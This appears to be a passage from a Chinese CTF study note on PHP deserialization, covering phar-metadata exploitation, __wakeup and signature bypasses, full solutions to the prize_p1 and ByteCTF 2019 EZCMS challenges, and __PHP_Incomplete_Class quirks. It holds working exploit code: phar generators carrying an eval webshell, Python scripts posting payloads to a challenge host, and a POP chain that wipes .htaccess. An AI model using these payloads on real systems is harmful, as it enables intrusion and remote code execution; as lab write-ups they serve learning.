            }else{
                $myfile = fopen("./upload/".$_FILES["file"]["name"], "w");
                fwrite($myfile, $content);
                fclose($myfile);
                echo "上传成功 ./upload/".$_FILES["file"]["name"];
            }
        }
    }else{
        echo "dky不喜欢这个文件 .".$extension;
    }
}
```

只允许上传gif、jpeg、jpg、png类型的照片，检测phar标志。

```PHP
<?php

class LoveNss
{
    public $ljt;
    public $dky;
    public $cmd = 'eval($_POST[1]);';

    public function __construct()
    {
        $this->ljt = "Misc";
        $this->dky = "Re";
    }
}
$lovenss = new LoveNss();
$phar = new Phar("web.phar");
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->setMetadata($lovenss);
$phar->addFromString("test.txt","test");
$phar->stopBuffering();
```

生成的phar放入10 editor里面，\-8\~\-5，为0x0002，是sha1签名，sha1签名只签名20个字节。

![image\.png](图片和附件/image%2014.png)

由于我们要绕过\_\_wakeup方法，就要修改序列化内容，紧接着就要修改签名，要不然PHP无法正确解析这个phar文件。我们可以通过修改属性个数，假如属性个数大于原本的个数，就会绕过\_\_wakeup方法。由于检测了phar标志，我们可以进行gzip压缩。

```Python
import gzip
from hashlib import sha1

with open('./web.phar','rb') as file:
    f = file.read()
s = f[:-28]
s = s.replace(b'3:{',b'4:{')  #将3修改为4
h = f[-8:]
newf = s + sha1(s).digest() + h
newf = gzip.compress(newf)
with open('./3.png','wb') as file:
    file.write(newf)
```

![image\.png](图片和附件/image%2056.png)

#### prize\_p1

代码审计：

```PHP
<?php
highlight_file(__FILE__);
class getflag {
    function __destruct() {
        echo getenv("FLAG"); //这里我们可以得到flag
    }
}

class A {
    public $config;
    function __destruct() {
        if ($this->config == 'w') {
            $data = $_POST[0];
            if (preg_match('/get|flag|post|php|filter|base64|rot13|read|data/i', $data)) {
                die("我知道你想干吗，我的建议是不要那样做。");
            }
            file_put_contents("./tmp/a.txt", $data);  //这里我们可以写入内容
        } else if ($this->config == 'r') {
            $data = $_POST[0];
            if (preg_match('/get|flag|post|php|filter|base64|rot13|read|data/i', $data)) {
                die("我知道你想干吗，我的建议是不要那样做。");
            }
            echo file_get_contents($data);  //这里我们可以读取内容
        }
    }
}
if (preg_match('/get|flag|post|php|filter|base64|rot13|read|data/i', $_GET[0])) {
// 过滤了 get flag post php filter base64 rot13 read data
    die("我知道你想干吗，我的建议是不要那样做。");
}
unserialize($_GET[0]);  //反序列化的结果并没有被赋值，垃圾回收机制会立即标记并释放其内存。
throw new Error("那么就从这里开始起航吧");
```

思路：

```PHP
<?php
class A {
    public $config = 'w'; //上传还是读取
}
$a = new A();
echo serialize($a);
//O:1:"A":1:{s:6:"config";s:1:"w";}
```

我们肯定先要写入，unserialize进行反序列化后并没有赋值给任何变量，所以会直接触发gc回收机制，调用\_\_destruct方法。

```PHP
<?php
class getflag {
    function __destruct() {
        echo getenv("FLAG");
    }
}
$flag = array(new getflag(),NULL);
$phar = new Phar("web.phar");
$phar -> startBuffering();
$phar -> setStub("<?php __HALT_COMPILER(); ?>");
$phar -> setMetadata($flag);
$phar -> addFromString("test.txt","test");
$phar -> stopBuffering();
```

此代码生成的文件就是我们要上传的内容。

由于其中含有过滤内容，所以我们要进行gzip压缩，并修改null的索引，让其为i:0。

```Python
import requests
import gzip
from hashlib import sha1

url = 'http://node4.anna.nssctf.cn:28956/?0=a:2:{i:0;O:1:"A":1:{s:6:"config";s:1:"w";}i:0;i:0;}'

with open('./web.phar','rb') as file:
    content = file.read()
    s = content[:-28]
    s = s.replace(b'i:1',b'i:0')
    h = content[-8:]
    content = s + sha1(s).digest() + h
    content = gzip.compress(content)
    print(content)
    data = {'0' : content}
    res = requests.post(url,data=data)
    print(res.text)
```

![image\.png](图片和附件/image%2042.png)

#### \[ByteCTF 2019\]EZCMS

信息收集：

![image\.png](图片和附件/image%208.png)

username和password发送给index\.php文件。随便输入一些内容，提交。

![image\.png](图片和附件/image%2017.png)

![image\.png](图片和附件/image%2053.png)

php版本为7\.3，服务器为Apache，还发现了一个hash值。

我们接着目录扫描

![image\.png](图片和附件/image%2057.png)

发现了备份文件。下载下来，并打开。

```PHP
//index.php
<?php
error_reporting(0);
include('config.php');
if (isset($_POST['username']) && isset($_POST['password'])){
    $username = $_POST['username'];
    $password = $_POST['password'];
    $username = urldecode($username);
    $password = urldecode($password);
    if ($password === "admin"){ //$password不能等于admin
        die("u r not admin !!!");
    }
    $_SESSION['username'] = $username;
    $_SESSION['password'] = $password;

    if (login()){ //跟进login
        echo '<script>location.href="upload.php";</script>';
    }
}
```

```PHP
// config.php
function login(){

    $secret = "********";
    setcookie("hash", md5($secret."adminadmin"));
    return 1; //永远返回1 ，这也就是为啥

}
//发现上面所看到的hash值为$secret.adminadmin的md5加密
```

接着跟进upload\.php

```PHP
// upload.php
<?php
include ("config.php");
if (isset($_FILES['file'])){ //上传文件存在时
    $file_tmp = $_FILES['file']['tmp_name'];
    $file_name = $_FILES['file']['name'];
    $file_size = $_FILES['file']['size'];
    $file_error = $_FILES['file']['error'];
    if ($file_error > 0){
        die("something error");
    }
    $admin = new Admin($file_name, $file_tmp, $file_size); //1. 跟进Admin
    $admin->upload_file(); //跟进1. Admin upload_file
}else{
    $sandbox = 'sandbox/'.md5($_SERVER['REMOTE_ADDR']);  //由于我们第一次登录并没有上传文件，所以执行的是这里。
    if (!file_exists($sandbox)){
        mkdir($sandbox, 0777, true); //创建一个目录
    }
    if (!is_file($sandbox.'/.htaccess')){
        file_put_contents($sandbox.'/.htaccess', 'lolololol, i control all'); //创建一个.htaccess文件
    }
    echo "view my file : "."<br>";
    $path = "./".$sandbox;
    $dir = opendir($path); 
    while (($filename = readdir($dir)) !== false){
        if ($filename != '.' && $filename != '..'){
            $files[] = $filename;
        }
    }
    foreach ($files as $k=>$v){
        $filepath = $path.'/'.$v;
        echo <<<EOF
        <div style="width: 1000px; height: 30px;">
        <Ariel>filename: {$v}</Ariel>
        <a href="view.php?filename={$v}&filepath={$filepath}">view detail</a>
</div>
EOF;
    }
    closedir($dir);
    //这段代码的作用相当于windows的dir

}
```

1. Admin

```PHP
// config.php
class Admin{
    public $size;
    public $checker;
    public $file_tmp;
    public $filename;
    public $upload_dir;
    public $content_check;

    function __construct($filename, $file_tmp, $size)
    {
        $this->upload_dir = 'sandbox/'.md5($_SERVER['REMOTE_ADDR']);  //命名了一个目录
        if (!file_exists($this->upload_dir)){
            mkdir($this->upload_dir, 0777, true); //目录不存在时，创建一个目录
        }
        if (!is_file($this->upload_dir.'/.htaccess')){
            file_put_contents($this->upload_dir.'/.htaccess', 'lolololol, i control all');
            //没有.htaccess文件时，创建一个文件，并给里面写入lolololol, i control all，.htaccess所在
            //目录的文件，我们无法正常访问，状态码为500.
        }
        $this->size = $size;
        $this->filename = $filename;
        $this->file_tmp = $file_tmp;
        $this->content_check = new Check($this->file_tmp); // 2 跟进Check
        $profile = new Profile(); // 3. Profile
        $this->checker = $profile->is_admin(); // 返回upload.php
    }

    public function upload_file(){

        if (!$this->checker){
            die('u r not admin'); 
        }
        $this->content_check -> check();
        $tmp = explode(".", $this->filename); //用.分割字符串，
        $ext = end($tmp); // 取后缀
        if ($this->size > 204800){
            die("your file is too big");
        }
        move_uploaded_file($this->file_tmp, $this->upload_dir.'/'.md5($this->filename).'.'.$ext);
        //将文件移动到指定目录，返回upload.php，到此我们文件上传就成功了。但是php文件无法被解析，我们还要想办法改变.htaccess文件的内容。
    }

    public function __call($name, $arguments)
    {

    }
}
```

2. Check

```PHP
// config.php
class Check{
    public $filename;

    function __construct($filename)
    {
        $this->filename = $filename;
    }

    function check(){
        $content = file_get_contents($this->filename);
        $black_list = ['system','eval','exec','+','passthru','`','assert']; //主要就是查看文件内容是否有过滤内容
        foreach ($black_list as $k=>$v){
            if (stripos($content, $v) !== false){ //stripos不区分大小写，对大小写不敏感，我们接着返回到 1 Admin
                die("your file make me scare");
            }
        }
        return 1;
    }
}
```

3. Profile

```PHP
class Profile{

    public $username;
    public $password;
    public $admin;

    public function is_admin(){
        $this->username = $_SESSION['username'];
        $this->password = $_SESSION['password'];
        $secret = "********";
        if ($this->username === "admin" && $this->password != "admin"){
            if ($_COOKIE['user'] === md5($secret.$this->username.$this->password)){
            //当条件为True时，返回1，md5($secret.username.password),看起来像是md5拓展攻击。
            //接着返回 1 Admin
                return 1;
            }
        }
        return 0;

    }
    function __call($name, $arguments)
    {
        $this->admin->open($this->username, $this->password);
    }
}
```

我们要成功上传一个🐎，🐎的内容不能包含\['system','eval','exec','\+','passthru','\`','assert'\]，$\_COOKIE\['user'\] === md5\($secret\.$this\-\>username\.$this\-\>password\)必须成立。

![image\.png](图片和附件/image%2040.png)

![屏幕截图 2025\-05\-28 082044\.png](图片和附件/屏幕截图%202025-05-28%20082044.png)

🐎上传成功了，无法被解析。想办法清空\.htaccess。点击view detail，可以进入view\.php。

我们紧接着审计代码。

```PHP
//view.php
<?php
error_reporting(0);
include ("config.php");
$file_name = $_GET['filename'];
$file_path = $_GET['filepath'];
$file_name=urldecode($file_name);
$file_path=urldecode($file_path);
$file = new File($file_name, $file_path);  //跟进4 File
$res = $file->view_detail(); 
$mine = $res['mine'];
$store_path = $res['store_path'];
```

4. File

```PHP

public function view_detail(){

    if (preg_match('/^(phar|compress|compose.zlib|zip|rar|file|ftp|zlib|data|glob|ssh|expect)/i', $this->filepath)){
        die("nonono~");
    }
    $mine = mime_content_type($this->filepath); //mime_content_type源码中有：php_stream_open_wrapper_ex,可以触发phar反序列化
    $store_path = $this->open($this->filename, $this->filepath);
    $res['mine'] = $mine;
    $res['store_path'] = $store_path;
    return $res;

}
```

我们开始寻找pop链。Profile类里面有\_\_call方法，当调用这个类中不存在的方法时，会触发\_\_call方法。

```PHP
function __call($name, $arguments)
{
    $this->admin->open($this->username, $this->password); // 1
    //admin = new ZipArchive();
}
```

File类中发现\_\_destruct方法：

```PHP
function __destruct()
{
    if (isset($this->checker)){
        $this->checker->upload_file();  // 2 checker = new Profile 会触发__call方法
    }
}
```

ZipArchive类的open函数，当第二个参数为ZIPARCHIVE::OVERWRITE，会忽略原先的内容，相当于删除了\.htaccess。需要注意的是，实例化的实现必须在\_\_construct\(\)方法中实现。

```PHP
<?php
class File
{
    public $checker;
    function __construct($checker){
        $this->checker = $checker;
    }

}
class Profile
{

    public $username;
    public $password;
    public $admin;
    function __construct($username, $password, $admin){
        $this->username = $username;
        $this->password = $password;
        $this->admin = $admin;
    }
}
$admin = new ZipArchive();
$password = ZIPARCHIVE::*OVERWRITE*; //这里不能带引号
$username = '/var/www/html/sandbox/7b999bada6beb811d0af4623111b88c3/.htaccess';
$checker = new Profile($username,$password,$admin);
$file = new File($checker);
$phar = new Phar('1.phar');
$phar -> startBuffering();
$phar -> setStub('<?php __HALT_COMPILER(); ?>');
$phar -> setMetadata($file);
$phar -> addFromString('test.txt','test');
$phar -> stopBuffering();
```

上传phar文件。

由于不能phar开头，所以我们可以这样。

![image\.png](图片和附件/image%2010.png)

![image\.png](图片和附件/image%2028.png)

### \_\_PHP\_Incomplete\_Class

在反序列化的过程中，尝试反序列化一个未定义的类。

```PHP
<?php
$unser = unserialize('O:1:"B":1:{s:4:"name";s:5:"hello";}');
var_dump($unser);
//执行结果:
/*
D:\luke\php\phpstudy_pro\WWW\temporary123.com\temporary4.php:3:
class __PHP_Incomplete_Class#1 (2) {
  public $__PHP_Incomplete_Class_Name =>
  string(1) "B"
  public $name =>
  string(5) "hello"
}
*/
```

原先的类名被转换为了\_\_PHP\_Incomplete\_Class\_Name的属性值，原先的对象被转换为了\_\_PHP\_Incomplete\_Class对象，剩下的参数以及属性值没变。

正常情况下serialize\(unserialize\($serializedata\)\)===$serializedata。假如我们人为的构造一个，那就不一样了。

**注意：** 不要真的实例化\_\_PHP\_Incomplete\_Class，其为内置类，实例化会报错。

```PHP
<?php
class __PHP_Incomplete_Class{
    public $name='wArn';
    public $age='25';
}
echo serialize(new __PHP_Incomplete_Class());
// Fatal error: Cannot declare class __PHP_Incomplete_Class, because the name is already in use in D:\luke\php\phpstudy_pro\WWW\temporary123.com\temporary4.php on line 2
```

我们可以这样：

```PHP
<?php
class PHP_Incomplete_Class{
    public $name='wArn';
    public $age='25';
}
echo serialize(new PHP_Incomplete_Class());
//O:20:"PHP_Incomplete_Class":2:{s:4:"name";s:4:"wArn";s:3:"age";s:2:"25";}
// 修改类的名称以及长度
//O:22:"__PHP_Incomplete_Class":2:{s:4:"name";s:4:"wArn";s:3:"age";s:2:"25";}
```

回归正题：

```PHP
<?php
var_dump(unserialize('O:22:"__PHP_Incomplete_Class":2:{s:4:"name";s:4:"wArn";s:3:"age";s:2:"25";}'));
/*
class __PHP_Incomplete_Class#1 (2) {
  public $name =>
  string(4) "wArn"
  public $age =>
  string(2) "25"
}
对于此类，反序列化后，并没有再产生一个描述__PHP_Incomplete_Class对象的另一个__PHP_Incomplete_Class对象。
```

我们再对其序列化。

```PHP
var_dump(serialize(unserialize('O:22:"__PHP_Incomplete_Class":2:{s:4:"name";s:4:"wArn";s:3:"age";s:2:"25";}')));
//string(75) "O:22:"__PHP_Incomplete_Class":1:{s:4:"name";s:4:"wArn";s:3:"age";s:2:"25";}"
```

可以看到属性个数\-1。

由于属性个数\-1，所以serialize\(unserialize\($incomplete\_obj\)\!==$incomplete\_obj。

\_\_PHP\_Incomplete\_Class对象的属性个数不为0时，serialize\(unserialize\($incompl ete\_obj\)\!==$incomplete\_obj恒成立，属性个数为0时，serialize\(unserialize\($incomplete\_obj\)\)===$incomplete\_obj。

当只有一个属性时。

```PHP
var_dump(serialize(unserialize('O:22:"__PHP_Incomplete_Class":1:{s:4:"name";s:4:"wArn";}')));
// string(34) "O:22:"__PHP_Incomplete_Class":0:{}" 属性会直接消失。
```

这两个特性可能会出题，现在还没见过了。

